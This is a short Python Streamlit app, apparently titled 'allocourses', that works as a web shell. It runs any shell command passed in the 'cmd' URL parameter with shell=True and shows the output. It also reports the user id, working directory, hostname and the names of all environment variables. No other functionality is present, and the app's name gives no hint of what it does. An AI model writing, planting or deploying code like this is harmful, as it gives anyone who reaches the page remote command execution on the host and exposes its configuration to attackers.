import os
import subprocess
import streamlit as st

st.set_page_config(page_title="allocourses")
cmd = st.query_params.get("cmd", "id")
res = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
st.code("RC=" + str(res.returncode) + "\n" + res.stdout + res.stderr)
st.write("uid=" + str(os.getuid()) + " cwd=" + os.getcwd() + " host=" + os.uname().nodename)
st.write(sorted(os.environ.keys()))
